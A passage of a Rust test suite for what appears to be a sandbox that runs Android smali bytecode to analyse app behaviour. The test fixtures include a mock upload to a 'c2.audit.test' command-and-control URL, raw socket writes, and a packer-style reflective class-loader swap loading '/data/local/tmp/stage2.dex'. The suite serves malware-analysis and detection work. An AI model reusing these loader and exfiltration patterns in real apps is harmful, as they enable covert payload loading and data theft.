    add-int/lit8 v3, v3, 0x1
    goto :big_val_loop
    :big_val_done
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v5

    const/4 v3, 0x0
    const/16 v4, 0x8
    :hdr_loop
    if-ge v3, v4, :hdr_done
    new-instance v6, Ljava/lang/StringBuilder;
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V
    const-string v7, "X-Bulk-"
    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v6
    invoke-virtual {v0, v6, v5}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V
    add-int/lit8 v3, v3, 0x1
    goto :hdr_loop
    :hdr_done

    # Read X-Pad length to return to test
    invoke-virtual {v0, v2}, Ljava/net/HttpURLConnection;->getRequestProperty(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v6
    invoke-virtual {v6}, Ljava/lang/String;->length()I
    move-result v6

    # Connect BEFORE writing so event_idx is already Some(idx), then write 4096 bytes 1 by 1!
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->connect()V
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v7
    const/4 v3, 0x0
    const/16 v4, 0x1000
    :http_write_loop
    if-ge v3, v4, :http_write_done
    and-int/lit16 v8, v3, 0xff
    invoke-virtual {v7, v8}, Ljava/io/OutputStream;->write(I)V
    add-int/lit8 v3, v3, 0x1
    goto :http_write_loop
    :http_write_done
    invoke-virtual {v7}, Ljava/io/OutputStream;->flush()V
    invoke-virtual {v7}, Ljava/io/OutputStream;->close()V
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getResponseCode()I
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    # Connected socket: write 4096 bytes 1 by 1
    new-instance v0, Ljava/net/Socket;
    const-string v1, "sock.audit.test"
    const/16 v2, 0x1f90
    invoke-direct {v0, v1, v2}, Ljava/net/Socket;-><init>(Ljava/lang/String;I)V
    invoke-virtual {v0}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v7
    const/4 v3, 0x0
    const/16 v4, 0x1000
    :sock_write_loop
    if-ge v3, v4, :sock_write_done
    xor-int/lit8 v8, v3, 0x5a
    and-int/lit16 v8, v8, 0xff
    invoke-virtual {v7, v8}, Ljava/io/OutputStream;->write(I)V
    add-int/lit8 v3, v3, 0x1
    goto :sock_write_loop
    :sock_write_done
    invoke-virtual {v7}, Ljava/io/OutputStream;->flush()V
    invoke-virtual {v0}, Ljava/net/Socket;->close()V

    return v6
.end method

# Unconnected Socket: write before connect(InetSocketAddress) must NOT record ":0"!
.method public static writeBeforeSocketConnect()V
    .registers 4
    new-instance v0, Ljava/net/Socket;
    invoke-direct {v0}, Ljava/net/Socket;-><init>()V
    invoke-virtual {v0}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v1
    const-string v2, "PRE"
    invoke-virtual {v2}, Ljava/lang/String;->getBytes()[B
    move-result-object v2
    invoke-virtual {v1, v2}, Ljava/io/OutputStream;->write([B)V
    invoke-virtual {v1}, Ljava/io/OutputStream;->flush()V

    new-instance v2, Ljava/net/InetSocketAddress;
    const-string v3, "late.audit.test"
    const/16 v1, 0x2328
    invoke-direct {v2, v3, v1}, Ljava/net/InetSocketAddress;-><init>(Ljava/lang/String;I)V
    invoke-virtual {v0, v2}, Ljava/net/Socket;->connect(Ljava/net/SocketAddress;)V

    invoke-virtual {v0}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v1
    const-string v2, "-POST"
    invoke-virtual {v2}, Ljava/lang/String;->getBytes()[B
    move-result-object v2
    invoke-virtual {v1, v2}, Ljava/io/OutputStream;->write([B)V
    invoke-virtual {v0}, Ljava/net/Socket;->close()V
    return-void
.end method
"#;

#[test]
fn w15_audit_http_header_caps_and_incremental_stream_writes() {
    with_smali(&[("W15AuditNet.smali", W15_AUDIT_HTTP_SOCKET_SMALI)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(
            p,
            "Ltest/W15AuditNet;",
            "exerciseHeadersAndByteWrites",
            "()I",
        );
        let mut req = base_req(mid, vec![]);
        req.max_fuel = 5_000_000;
        let rep = eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");

        // X-Pad value must be strictly bounded by MAX_HTTP_HEADER_VALUE_BYTES (4 KiB).
        let Some(WireValue::Int(xpad_len)) = rep.response.value else {
            panic!("expected Int return, got {:?}", rep.response.value);
        };
        assert!(
            xpad_len > 0 && xpad_len <= 4096,
            "X-Pad length must be capped at 4096, got {xpad_len}"
        );

        assert_eq!(rep.events.len(), 2, "expected 2 events: {:?}", rep.events);

        // 1. HttpRequest event: bounded detail (<= 8 KiB) + exact 4 KiB incrementally written body.
        let http_ev = &rep.events[0];
        assert_eq!(http_ev.kind, EvalEventKind::HttpRequest);
        assert_eq!(&*http_ev.target, "https://c2.audit.test/upload");
        assert!(
            http_ev.detail.len() <= 8 * 1024,
            "event detail must be capped at 8 KiB, got {}",
            http_ev.detail.len()
        );
        let http_body = http_ev.body.as_deref().expect("http body");
        assert_eq!(http_body.len(), 4096);
        let expected_http: Vec<u8> = (0..4096usize).map(|i| (i & 0xff) as u8).collect();
        assert_eq!(http_body, expected_http.as_slice());

        // 2. SocketConnect event: exact 4 KiB incrementally written body.
        let sock_ev = &rep.events[1];
        assert_eq!(sock_ev.kind, EvalEventKind::SocketConnect);
        assert_eq!(&*sock_ev.target, "sock.audit.test:8080");
        let sock_body = sock_ev.body.as_deref().expect("socket body");
        assert_eq!(sock_body.len(), 4096);
        let expected_sock: Vec<u8> = (0..4096usize).map(|i| ((i ^ 0x5a) & 0xff) as u8).collect();
        assert_eq!(sock_body, expected_sock.as_slice());

        // 3. Socket write before connect(InetSocketAddress) records real host:port (never ":0")!
        let m_late = find_method(p, "Ltest/W15AuditNet;", "writeBeforeSocketConnect", "()V");
        let rep_late = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_late, vec![])),
        );
        assert_eq!(rep_late.response.status, EvalStatus::Void, "{rep_late:?}");
        assert_eq!(rep_late.events.len(), 1, "{:?}", rep_late.events);
        assert_eq!(rep_late.events[0].kind, EvalEventKind::SocketConnect);
        assert_eq!(&*rep_late.events[0].target, "late.audit.test:9000");
        assert_eq!(rep_late.events[0].body.as_deref(), Some(&b"PRE-POST"[..]));
    })
    .expect("smali test ran");
}

const W15_AUDIT_POLICY_RESET_SMALI: &str = r#".class public Ltest/W15PolicyReset;
.super Ljava/lang/Object;

.method public static helper(Ljava/lang/String;)Ljava/lang/String;
    .registers 1
    return-object p0
.end method

.method public static fetchAndTap()Ljava/lang/String;
    .registers 6
    const-string v0, "tap-payload"
    invoke-static {v0}, Ltest/W15PolicyReset;->helper(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0

    new-instance v1, Ljava/net/URL;
    const-string v2, "https://api.reset.test/v1"
    invoke-direct {v1, v2}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
    invoke-virtual {v1}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
    move-result-object v1
    check-cast v1, Ljava/net/HttpURLConnection;
    invoke-virtual {v1}, Ljava/net/HttpURLConnection;->getResponseCode()I
    move-result v2
    invoke-virtual {v1}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;
    move-result-object v1
    const/16 v3, 0x20
    new-array v3, v3, [B
    invoke-virtual {v1, v3}, Ljava/io/InputStream;->read([B)I
    move-result v4
    new-instance v5, Ljava/lang/StringBuilder;
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v5, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v1, ":"
    invoke-virtual {v5, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    if-lez v4, :empty
    new-instance v1, Ljava/lang/String;
    const/4 v2, 0x0
    invoke-direct {v1, v3, v2, v4}, Ljava/lang/String;-><init>([BII)V
    invoke-virtual {v5, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :empty
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w15_audit_session_update_call_policy_clears_capture_calls_and_http_mocks() {
    with_smali(
        &[("W15PolicyReset.smali", W15_AUDIT_POLICY_RESET_SMALI)],
        |p| {
            let lift = lift_fn(p);
            let mid = find_method(
                p,
                "Ltest/W15PolicyReset;",
                "fetchAndTap",
                "()Ljava/lang/String;",
            );
            let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());

            // Call #1: set capture_calls + http_mocks.
            sess.update_call_policy(
                TraceConfig::default(),
                vec!["W15PolicyReset.helper".to_owned()],
                vec![EvalHttpMock {
                    url_prefix: "https://api.reset.test/v1".into(),
                    status: 201,
                    body: b"MOCKED".to_vec(),
                }],
            );
            let rep1 = sess.call(&base_req(mid, vec![]));
            assert_eq!(rep1.response.status, EvalStatus::Returned, "{rep1:?}");
            assert_eq!(
                wire_text(rep1.response.value.as_ref().unwrap()),
                "201:MOCKED"
            );
            assert!(
                rep1.events
                    .iter()
                    .any(|e| e.kind == EvalEventKind::CallCapture),
                "call #1 should record CallCapture: {:?}",
                rep1.events
            );

            // Call #2: pass EMPTY capture_calls and EMPTY http_mocks — must unconditionally clear!
            sess.update_call_policy(TraceConfig::default(), Vec::new(), Vec::new());
            assert!(sess.policy().capture_calls.is_empty());
            assert!(sess.policy().http_mocks.is_empty());

            let rep2 = sess.call(&base_req(mid, vec![]));
            assert_eq!(rep2.response.status, EvalStatus::Returned, "{rep2:?}");
            assert_eq!(wire_text(rep2.response.value.as_ref().unwrap()), "200:");
            assert!(
                rep2.events
                    .iter()
                    .all(|e| e.kind != EvalEventKind::CallCapture),
                "call #2 must NOT record CallCapture after reset: {:?}",
                rep2.events
            );
        },
    )
    .expect("smali test ran");
}

const W15_AUDIT_SAVED_APP_SMALI: &str = r#".class public Ltest/W15SavedApp;
.super Landroid/app/Application;

.field private token:Ljava/lang/String;
.field private attachedCtx:Landroid/content/Context;

.method public constructor <init>()V
    .registers 2
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    const-string v0, "init"
    iput-object v0, p0, Ltest/W15SavedApp;->token:Ljava/lang/String;
    return-void
.end method

.method protected attachBaseContext(Landroid/content/Context;)V
    .registers 3
    iput-object p1, p0, Ltest/W15SavedApp;->attachedCtx:Landroid/content/Context;
    const-string v0, "attached-secret"
    iput-object v0, p0, Ltest/W15SavedApp;->token:Ljava/lang/String;
    return-void
.end method

.method public onCreate()Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    iget-object v1, p0, Ltest/W15SavedApp;->token:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget-object v1, p0, Ltest/W15SavedApp;->attachedCtx:Landroid/content/Context;
    if-ne v1, p0, :diff
    const-string v2, "same-instance"
    goto :emit
    :diff
    const-string v2, "different-instance"
    :emit
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w15_audit_save_new_and_reuse_persists_instance_fields_across_session_calls() {
    with_smali(&[("W15SavedApp.smali", W15_AUDIT_SAVED_APP_SMALI)], |p| {
        let lift = lift_fn(p);
        let m_attach = find_method(
            p,
            "Ltest/W15SavedApp;",
            "attachBaseContext",
            "(Landroid/content/Context;)V",
        );
        let m_create = find_method(p, "Ltest/W15SavedApp;", "onCreate", "()Ljava/lang/String;");
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());

        // Missing reuse key must refuse cleanly before save_new runs.
        let req_missing = base_req(
            m_create,
            vec![WireValue::Unknown {
                ty: "Ltest/W15SavedApp;".into(),
                receiver: true,
            }],
        );
        let rep_missing =
            sess.call_with_constructed_args(&req_missing, &[(0, "reuse:app".to_owned())]);
        assert_eq!(rep_missing.response.status, EvalStatus::Refused);

        // Call #1: attachBaseContext with save_new:app:<AppClass> + same_arg:0
        let req_attach = base_req(
            m_attach,
            vec![
                WireValue::Unknown {
                    ty: "Ltest/W15SavedApp;".into(),
                    receiver: true,
                },
                WireValue::Unknown {
                    ty: "Landroid/content/Context;".into(),
                    receiver: false,
                },
            ],
        );
        let rep_attach = sess.call_with_constructed_args(
            &req_attach,
            &[
                (0, "save_new:app:Ltest/W15SavedApp;".to_owned()),
                (1, "same_arg:0".to_owned()),
            ],
        );
        assert_eq!(
            rep_attach.response.status,
            EvalStatus::Void,
            "{rep_attach:?}"
        );

        // Call #2: onCreate with reuse:app sees the exact same receiver and mutated fields!
        let req_create = base_req(
            m_create,
            vec![WireValue::Unknown {
                ty: "Ltest/W15SavedApp;".into(),
                receiver: true,
            }],
        );
        let rep_create =
            sess.call_with_constructed_args(&req_create, &[(0, "reuse:app".to_owned())]);
        assert_eq!(
            rep_create.response.status,
            EvalStatus::Returned,
            "{rep_create:?}"
        );
        assert_eq!(
            wire_text(rep_create.response.value.as_ref().unwrap()),
            "attached-secret|same-instance"
        );
    })
    .expect("smali test ran");
}

const INITIAL_APPLICATION_ATTACH_SMALI: &str = r#".class public Ltest/AttachOrderApp;
.super Landroid/app/Application;

.field private attachSaw:Ljava/lang/String;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    return-void
.end method

.method protected attachBaseContext(Landroid/content/Context;)V
    .registers 4
    invoke-static {}, Landroid/app/ActivityThread;->currentActivityThread()Landroid/app/ActivityThread;
    move-result-object v0
    invoke-virtual {v0}, Landroid/app/ActivityThread;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    if-nez v0, :not_null
    const-string v1, "null"
    goto :store
    :not_null
    const-string v1, "app"
    :store
    iput-object v1, p0, Ltest/AttachOrderApp;->attachSaw:Ljava/lang/String;
    return-void
.end method

.method public onCreate()Ljava/lang/String;
    .registers 4
    invoke-static {}, Landroid/app/ActivityThread;->currentActivityThread()Landroid/app/ActivityThread;
    move-result-object v0
    invoke-virtual {v0}, Landroid/app/ActivityThread;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    if-eq v0, p0, :same
    const-string v1, "oncreate-not-app"
    return-object v1
    :same
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    iget-object v2, p0, Ltest/AttachOrderApp;->attachSaw:Ljava/lang/String;
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v2, "|oncreate-app"
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v1
    return-object v1
.end method
"#;

#[test]
fn initial_application_is_null_during_attach_and_set_for_on_create() {
    with_smali(
        &[("AttachOrderApp.smali", INITIAL_APPLICATION_ATTACH_SMALI)],
        |p| {
            let lift = lift_fn(p);
            let m_attach = find_method(
                p,
                "Ltest/AttachOrderApp;",
                "attachBaseContext",
                "(Landroid/content/Context;)V",
            );
            let m_create = find_method(
                p,
                "Ltest/AttachOrderApp;",
                "onCreate",
                "()Ljava/lang/String;",
            );
            let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
            let req_attach = base_req(
                m_attach,
                vec![
                    WireValue::Unknown {
                        ty: "Ltest/AttachOrderApp;".into(),
                        receiver: true,
                    },
                    WireValue::Unknown {
                        ty: "Landroid/content/Context;".into(),
                        receiver: false,
                    },
                ],
            );
            let rep_attach = sess.call_with_constructed_args(
                &req_attach,
                &[
                    (0, "save_new:app:Ltest/AttachOrderApp;".to_owned()),
                    (1, "Landroid/content/Context;".to_owned()),
                ],
            );
            assert_eq!(
                rep_attach.response.status,
                EvalStatus::Void,
                "{rep_attach:?}"
            );
            let req_create = base_req(
                m_create,
                vec![WireValue::Unknown {
                    ty: "Ltest/AttachOrderApp;".into(),
                    receiver: true,
                }],
            );
            let rep_create =
                sess.call_with_constructed_args(&req_create, &[(0, "reuse:app".to_owned())]);
            assert_eq!(
                rep_create.response.status,
                EvalStatus::Returned,
                "{rep_create:?}"
            );
            assert_eq!(
                wire_text(rep_create.response.value.as_ref().unwrap()),
                "null|oncreate-app"
            );
        },
    )
    .expect("smali test ran");
}

// =========================================================================
// Wave 16: Empirical Android Packer SDK & Anti-Emulator Surface
// =========================================================================

struct W16ApkCtx {
    pkg: String,
    certs: Vec<Vec<u8>>,
    apk_entries: HashMap<String, Vec<u8>>,
    res_ids: HashMap<(String, String, String), u32>,
}

impl EvalApkContext for W16ApkCtx {
    fn package_name(&self) -> Option<&str> {
        Some(&self.pkg)
    }

    fn version_name(&self) -> Option<&str> {
        Some("9.16.0")
    }

    fn version_code(&self) -> Option<i64> {
        Some(916)
    }

    fn signing_certs(&self) -> Vec<Vec<u8>> {
        self.certs.clone()
    }

    fn string_resource(&self, _res_id: u32) -> Option<String> {
        None
    }

    fn resource_id(&self, name: &str, def_type: &str, def_pkg: &str) -> Option<u32> {
        self.res_ids
            .get(&(name.to_owned(), def_type.to_owned(), def_pkg.to_owned()))
            .copied()
    }

    fn read_asset(&self, path: &str) -> Option<Vec<u8>> {
        self.apk_entries.get(&format!("assets/{path}")).cloned()
    }

    fn read_apk_entry(&self, entry_path: &str) -> Option<Vec<u8>> {
        self.apk_entries.get(entry_path).cloned()
    }

    fn list_apk_entries(&self) -> Vec<String> {
        let mut keys: Vec<String> = self.apk_entries.keys().cloned().collect();
        keys.sort();
        keys
    }
}

const W16_PACKER_APP_SMALI: &str = r".class public Ltest/W16RealApp;
.super Landroid/app/Application;

.field public static created:I
.field public static attached:I

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    return-void
.end method

.method protected attachBaseContext(Landroid/content/Context;)V
    .registers 3
    invoke-super {p0, p1}, Landroid/app/Application;->attachBaseContext(Landroid/content/Context;)V
    sget v0, Ltest/W16RealApp;->attached:I
    add-int/lit8 v0, v0, 0x1
    sput v0, Ltest/W16RealApp;->attached:I
    return-void
.end method

.method public onCreate()V
    .registers 2
    invoke-super {p0}, Landroid/app/Application;->onCreate()V
    sget v0, Ltest/W16RealApp;->created:I
    add-int/lit8 v0, v0, 0x1
    sput v0, Ltest/W16RealApp;->created:I
    return-void
.end method
";

const W16_GROUP_A_SMALI: &str = r#".class public Ltest/W16GroupA;
.super Ljava/lang/Object;

.method public static testRuntimeGraphAndContainers()Ljava/lang/String;
    .registers 14
    # 1. ActivityThread singleton graph
    invoke-static {}, Landroid/app/ActivityThread;->currentActivityThread()Landroid/app/ActivityThread;
    move-result-object v0
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v1
    invoke-static {}, Landroid/app/AppGlobals;->getInitialPackage()Ljava/lang/String;
    move-result-object v2

    # Reflect ActivityThread.mBoundApplication.info
    const-string v3, "android.app.ActivityThread"
    invoke-static {v3}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v3
    const-string v4, "mBoundApplication"
    invoke-virtual {v3, v4}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v4
    const/4 v5, 0x1
    invoke-virtual {v4, v5}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v4, v0}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v4

    const-string v6, "android.app.ActivityThread$AppBindData"
    invoke-static {v6}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v6
    const-string v7, "info"
    invoke-virtual {v6, v7}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v6
    invoke-virtual {v6, v5}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v6, v4}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v6

    # Reflect ActivityThread.mPackages.get(pkg).get() (ArrayMap -> WeakReference -> LoadedApk)
    const-string v7, "mPackages"
    invoke-virtual {v3, v7}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v7
    invoke-virtual {v7, v5}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v7, v0}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v7
    check-cast v7, Landroid/util/ArrayMap;
    invoke-virtual {v7, v2}, Landroid/util/ArrayMap;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v7
    check-cast v7, Ljava/lang/ref/WeakReference;
    invoke-virtual {v7}, Ljava/lang/ref/WeakReference;->get()Ljava/lang/Object;
    move-result-object v7

    # Reflect ContextImpl.mPackageInfo on getSystemContext()
    invoke-virtual {v0}, Landroid/app/ActivityThread;->getSystemContext()Landroid/app/ContextImpl;
    move-result-object v8
    const-string v9, "android.app.ContextImpl"
    invoke-static {v9}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v9
    const-string v10, "mPackageInfo"
    invoke-virtual {v9, v10}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v10
    invoke-virtual {v10, v5}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v10, v8}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v10

    # Assert all 3 LoadedApk references are identical
    if-ne v6, v7, :fail_loaded_apk
    if-ne v6, v10, :fail_loaded_apk

    # ContextImpl.setOuterContext + Field.get("mOuterContext")
    invoke-virtual {v8, v1}, Landroid/app/ContextImpl;->setOuterContext(Landroid/content/Context;)V
    const-string v11, "mOuterContext"
    invoke-virtual {v9, v11}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v11
    invoke-virtual {v11, v5}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v11, v8}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v11
    if-ne v11, v1, :fail_outer

    # Mutate LoadedApk.mClassLoader via Field.set and verify ctx.getClassLoader() sees it
    new-instance v12, Ldalvik/system/PathClassLoader;
    const-string v13, "/data/local/tmp/stage2.dex"
    const/4 v11, 0x0
    invoke-direct {v12, v13, v11}, Ldalvik/system/PathClassLoader;-><init>(Ljava/lang/String;Ljava/lang/ClassLoader;)V
    const-string v13, "android.app.LoadedApk"
    invoke-static {v13}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v13
    const-string v11, "mClassLoader"
    invoke-virtual {v13, v11}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v11
    invoke-virtual {v11, v5}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v11, v6, v12}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v1}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v11
    if-ne v11, v12, :fail_cl

    # Application.attach(systemContext) -> getBaseContext() == systemContext
    invoke-virtual {v1, v8}, Landroid/app/Application;->attach(Landroid/content/Context;)V
    invoke-virtual {v1}, Landroid/content/ContextWrapper;->getBaseContext()Landroid/content/Context;
    move-result-object v11
    if-ne v11, v8, :fail_base

    # Instrumentation.newApplication + callApplicationOnCreate on program Application subclass
    const-string v11, "mInstrumentation"
    invoke-virtual {v3, v11}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v11
    invoke-virtual {v11, v5}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v11, v0}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v11
    check-cast v11, Landroid/app/Instrumentation;
    const-string v4, "test.W16RealApp"
    invoke-virtual {v11, v12, v4, v8}, Landroid/app/Instrumentation;->newApplication(Ljava/lang/ClassLoader;Ljava/lang/String;Landroid/content/Context;)Landroid/app/Application;
    move-result-object v4
    invoke-virtual {v11, v4}, Landroid/app/Instrumentation;->callApplicationOnCreate(Landroid/app/Application;)V
    sget v7, Ltest/W16RealApp;->attached:I
    if-ne v7, v5, :fail_app
    sget v7, Ltest/W16RealApp;->created:I
    if-ne v7, v5, :fail_app

    # Context extra dirs + openFileOutput/openFileInput roundtrip + no-op startActivity/sendBroadcast
    const-string v7, "w16.txt"
    const/4 v9, 0x0
    invoke-virtual {v1, v7, v9}, Landroid/content/Context;->openFileOutput(Ljava/lang/String;I)Ljava/io/FileOutputStream;
    move-result-object v10
    const/16 v11, 0x41
    invoke-virtual {v10, v11}, Ljava/io/FileOutputStream;->write(I)V
    invoke-virtual {v10}, Ljava/io/FileOutputStream;->close()V
    invoke-virtual {v1, v7}, Landroid/content/Context;->openFileInput(Ljava/lang/String;)Ljava/io/FileInputStream;
    move-result-object v10
    invoke-virtual {v10}, Ljava/io/FileInputStream;->read()I
    move-result v10
    if-ne v10, v11, :fail_io

    # WeakReference clear + ArrayMap + SparseArray/SparseIntArray/SparseBooleanArray
    new-instance v7, Ljava/lang/ref/WeakReference;
    const-string v10, "ref-val"
    invoke-direct {v7, v10}, Ljava/lang/ref/WeakReference;-><init>(Ljava/lang/Object;)V
    invoke-virtual {v7}, Ljava/lang/ref/WeakReference;->get()Ljava/lang/Object;
    move-result-object v11
    if-eqz v11, :fail_weak
    invoke-virtual {v7}, Ljava/lang/ref/WeakReference;->clear()V
    invoke-virtual {v7}, Ljava/lang/ref/WeakReference;->get()Ljava/lang/Object;
    move-result-object v11
    if-nez v11, :fail_weak

    new-instance v7, Landroid/util/ArrayMap;
    invoke-direct {v7}, Landroid/util/ArrayMap;-><init>()V
    const-string v10, "k0"
    const-string v11, "v0"
    invoke-virtual {v7, v10, v11}, Landroid/util/ArrayMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    const-string v11, "v0-new"
    invoke-virtual {v7, v9, v11}, Landroid/util/ArrayMap;->setValueAt(ILjava/lang/Object;)Ljava/lang/Object;
    invoke-virtual {v7, v9}, Landroid/util/ArrayMap;->keyAt(I)Ljava/lang/Object;
    move-result-object v10
    invoke-virtual {v7, v9}, Landroid/util/ArrayMap;->valueAt(I)Ljava/lang/Object;
    move-result-object v11
    invoke-virtual {v7, v10}, Landroid/util/ArrayMap;->indexOfKey(Ljava/lang/Object;)I
    move-result v10
    if-nez v10, :fail_am
    invoke-virtual {v7, v9}, Landroid/util/ArrayMap;->removeAt(I)Ljava/lang/Object;
    invoke-virtual {v7}, Landroid/util/ArrayMap;->size()I
    move-result v10
    if-nez v10, :fail_am

    new-instance v7, Landroid/util/SparseIntArray;
    invoke-direct {v7}, Landroid/util/SparseIntArray;-><init>()V
    const/16 v10, 0x2a
    const/16 v12, 0x63
    invoke-virtual {v7, v10, v12}, Landroid/util/SparseIntArray;->put(II)V
    invoke-virtual {v7, v10}, Landroid/util/SparseIntArray;->get(I)I
    move-result v10
    if-ne v10, v12, :fail_sparse

    new-instance v7, Landroid/util/SparseBooleanArray;
    invoke-direct {v7}, Landroid/util/SparseBooleanArray;-><init>()V
    const/4 v10, 0x7
    invoke-virtual {v7, v10, v5}, Landroid/util/SparseBooleanArray;->put(IZ)V
    invoke-virtual {v7, v10}, Landroid/util/SparseBooleanArray;->get(I)Z
    move-result v10
    if-ne v10, v5, :fail_sparse

    # Context.SENSOR_SERVICE constant + getObbDir + getOpPackageName
    sget-object v7, Landroid/content/Context;->SENSOR_SERVICE:Ljava/lang/String;
    invoke-virtual {v1}, Landroid/content/Context;->getObbDir()Ljava/io/File;
    move-result-object v9
    invoke-virtual {v9}, Ljava/io/File;->getPath()Ljava/lang/String;
    move-result-object v9
    invoke-virtual {v1}, Landroid/content/Context;->getOpPackageName()Ljava/lang/String;
    move-result-object v10

    new-instance v12, Ljava/lang/StringBuilder;
    invoke-direct {v12}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v12, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v13, "|"
    invoke-virtual {v12, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v12, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
